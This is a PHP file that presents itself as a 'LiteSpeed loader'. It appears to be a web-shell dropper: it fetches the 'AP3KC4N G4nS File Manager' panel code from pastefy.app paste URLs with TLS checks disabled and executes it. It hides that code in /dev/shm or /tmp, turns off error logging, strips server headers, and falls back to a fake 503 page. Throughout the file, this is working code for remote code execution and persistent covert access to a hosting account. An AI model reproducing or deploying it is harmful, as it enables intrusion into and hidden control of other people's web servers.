<?php
/**
 * AP3KC4N G4nS · LiteSpeed loader  (thin loader + cache)
 * -----------------------------------------------------
 * Single-file loader: fetch index.php dari sumber (GitHub raw / paste), simpan cache
 * DI LUAR webroot, lalu jalankan. Cocok untuk LiteSpeed / shared hosting.
 *
 * Param:
 *   ?refresh=1 / ?nocache=1  → paksa fetch ulang (kalau gagal, cache lama tetap dipakai)
 *   ?src=URL                 → sumber lain sekali jalan (hanya host di APC_FM_SRC_ALLOW)
 *
 * Cache: /dev/shm/apc_data → /tmp/apc_data → sys_get_temp_dir()/apc_data
 *        nama file di-salt dari folder + sumber, permission 0600, plus .bak versi sebelumnya.
 */
@ini_set('display_errors', '0');
@ini_set('log_errors', '0');
if (!headers_sent()) {
    @header_remove('X-Powered-By');
    @header_remove('X-PHP-Version');
}

/* ═══════════════════ CONFIG ═══════════════════ */
if (!defined('APC_FM_URL')) {
    // URL RAW isi index.php — harus mengembalikan SOURCE PHP, bukan HTML hasil render
    define('APC_FM_URL', 'https://pastefy.app/mI3kynzw/raw');
}
if (!defined('APC_FM_URL_ALT')) {
    define('APC_FM_URL_ALT', 'https://pastefy.app/kcmf4zis/raw');  // mirror / fallback (kosong = skip)
}
if (!defined('APC_FM_TTL')) {
    define('APC_FM_TTL', 300);              // detik
}
if (!defined('APC_FM_CACHE_DIR')) {
    define('APC_FM_CACHE_DIR', 'apc_data');
}
if (!defined('APC_FM_SRC_ALLOW')) {
    // host yang boleh dipakai lewat ?src=...  (kosong = fitur ?src dimatikan)
    define('APC_FM_SRC_ALLOW', '');
}
/* ══════════════════════════════════════════════ */

function apc_fm_ua() {
    return 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36';
}

function apc_fm_sources() {
    $out = array();
    $allow = trim((string)APC_FM_SRC_ALLOW);
    if ($allow !== '' && isset($_GET['src']) && is_string($_GET['src'])) {
        $s = trim($_GET['src']);
        $h = strtolower((string)parse_url($s, PHP_URL_HOST));
        $list = array_map('strtolower', array_map('trim', explode(',', $allow)));
        if (preg_match('#^https?://#i', $s) && $h !== '' && in_array($h, $list, true)) {
            $out[] = $s;
        }
    }
    foreach (array(APC_FM_URL, APC_FM_URL_ALT) as $u) {
        $u = trim((string)$u);
        if ($u !== '' && preg_match('#^https?://#i', $u)) $out[] = $u;
    }
    return array_values(array_unique($out));
}

function apc_fm_disabled($fn) {
    static $dis = null;
    if ($dis === null) {
        $dis = array();
        $raw = (string)@ini_get('disable_functions');
        if ($raw !== '') {
            foreach (preg_split('/\s*,\s*/', strtolower($raw)) as $p) {
                $p = trim($p);
                if ($p !== '') $dis[] = $p;
            }
        }
    }
    return in_array(strtolower($fn), $dis, true);
}

function apc_fm_fetch($url) {
    $body = '';
    if (function_exists('curl_init') && !apc_fm_disabled('curl_exec')) {
        $ch = @curl_init($url);
        if ($ch) {
            @curl_setopt_array($ch, array(
                CURLOPT_RETURNTRANSFER => 1,
                CURLOPT_FOLLOWLOCATION => 1,
                CURLOPT_SSL_VERIFYPEER => 0,
                CURLOPT_SSL_VERIFYHOST => 0,
                CURLOPT_CONNECTTIMEOUT => 6,
                CURLOPT_TIMEOUT        => 25,
                CURLOPT_USERAGENT      => apc_fm_ua(),
                CURLOPT_HTTPHEADER     => array('Cache-Control: no-cache'),
            ));
            $d    = @curl_exec($ch);
            $code = (int)@curl_getinfo($ch, CURLINFO_HTTP_CODE);
            @curl_close($ch);
            if (is_string($d) && ($code === 200 || $code === 0) && strlen($d) > 1000) $body = $d;
        }
    }
    if ($body === '' && @ini_get('allow_url_fopen') && !apc_fm_disabled('file_get_contents')) {
        $ctx = @stream_context_create(array('http' => array(
            'timeout'    => 25,
            'user_agent' => apc_fm_ua(),
            'header'     => "Cache-Control: no-cache\r\n",
        )));
        $d = @file_get_contents($url, false, $ctx);
        if (is_string($d) && strlen($d) > 1000) $body = $d;
    }
    if ($body !== '') {
        $body = ltrim($body, "\xEF\xBB\xBF \t\r\n");
        if (strpos($body, '<?php') === false) $body = '';   // jangan cache HTML / error page
    }
    return $body;
}

/** Yang di-cache harus benar-benar panel kita, bukan file PHP sembarangan. */
function apc_fm_is_panel($s) {
    if (!is_string($s) || strlen($s) < 5000) return false;
    if (strpos($s, '<?php') === false) return false;
    if (strpos($s, 'AP3KC4N G4nS File Manager') !== false) return true;
    return (strpos($s, 'FM_AUTH_MODE') !== false && strpos($s, 'fm_save_settings_to_index') !== false);
}

function apc_fm_cache_dirs() {
    $name = (string)APC_FM_CACHE_DIR;
    $out = array();
    if (DIRECTORY_SEPARATOR === '/') {
        $out[] = '/dev/shm/' . $name;
        $out[] = '/tmp/' . $name;
    }
    if (function_exists('sys_get_temp_dir')) {
        $out[] = rtrim((string)@sys_get_temp_dir(), '/\\') . DIRECTORY_SEPARATOR . $name;
    }
    return $out;
}

function apc_fm_pick_dir() {
    static $dir = null;
    if ($dir !== null) return $dir;
    foreach (apc_fm_cache_dirs() as $d) {
        if (!is_dir($d)) @mkdir($d, 0700, true);
        if (is_dir($d) && is_writable($d)) { $dir = $d; return $dir; }
    }
    $dir = '';
    return $dir;
}

function apc_fm_cache_file() {
    $dir = apc_fm_pick_dir();
    if ($dir === '') return '';
    $salt = substr(md5(__DIR__ . '|' . implode('|', apc_fm_sources())), 0, 12);
    return $dir . DIRECTORY_SEPARATOR . 'apc_' . $salt . '.php';
}

function apc_fm_run() {
    $base    = __DIR__;
    $local   = $base . DIRECTORY_SEPARATOR . 'index.php';
    $force   = isset($_GET['refresh']) || isset($_GET['nocache']);
    $cache   = apc_fm_cache_file();
    $bak     = ($cache !== '') ? ($cache . '.bak') : '';
    $serve   = '';
    $temp    = '';

    // cache lama di folder situs dibersihkan
    foreach (array('.apc_ls_cache.php', '.apc_cache.php') as $old) {
        $p = $base . DIRECTORY_SEPARATOR . $old;
        if (is_file($p)) @unlink($p);
    }

    $fresh = ($cache !== '' && is_file($cache) && (time() - (int)@filemtime($cache) < (int)APC_FM_TTL));
    if ($fresh && !$force) {
        $serve = $cache;
    } else {
        $src = '';
        foreach (apc_fm_sources() as $u) {
            $b = apc_fm_fetch($u);
            if ($b !== '' && apc_fm_is_panel($b)) { $src = $b; break; }
        }
        if ($src !== '' && $cache !== '') {
            $tmp = $cache . '.' . getmypid() . '.tmp';
            if (@file_put_contents($tmp, $src) !== false) {
                @chmod($tmp, 0600);
                if (is_file($cache)) @copy($cache, $bak);
                if (!@rename($tmp, $cache)) @unlink($tmp);
            }
            if (is_file($cache)) $serve = $cache;
        } elseif ($src !== '') {
            $t = @tempnam(sys_get_temp_dir(), 'apc_ls_');
            if ($t !== false && @file_put_contents($t, $src) !== false) {
                @chmod($t, 0600);
                $serve = $t;
                $temp  = $t;
            }
        }
        if ($serve === '') {
            if ($cache !== '' && is_file($cache)) $serve = $cache;       // fetch gagal → cache lama
            elseif (is_file($local))                $serve = $local;     // fallback index.php lokal
        }
    }

    if ($serve === '' || !is_readable($serve) || @filesize($serve) < 1000) {
        http_response_code(503);
        if (!headers_sent()) @header('Content-Type: text/html; charset=utf-8');
        echo '<!DOCTYPE html><html><head><title>503 Service Unavailable</title></head><body><h1>Service Unavailable</h1></body></html>';
        return;
    }

    // index.php harus tahu folder aslinya (bukan folder cache)
    if (!defined('APC_BASE_DIR'))  define('APC_BASE_DIR',  $base);
    if (!defined('APC_BASE_FILE')) define('APC_BASE_FILE', $local);

    while (function_exists('ob_get_level') && ob_get_level() > 0) { @ob_end_clean(); }
    require $serve;

    if ($temp !== '') @unlink($temp);
}

apc_fm_run();
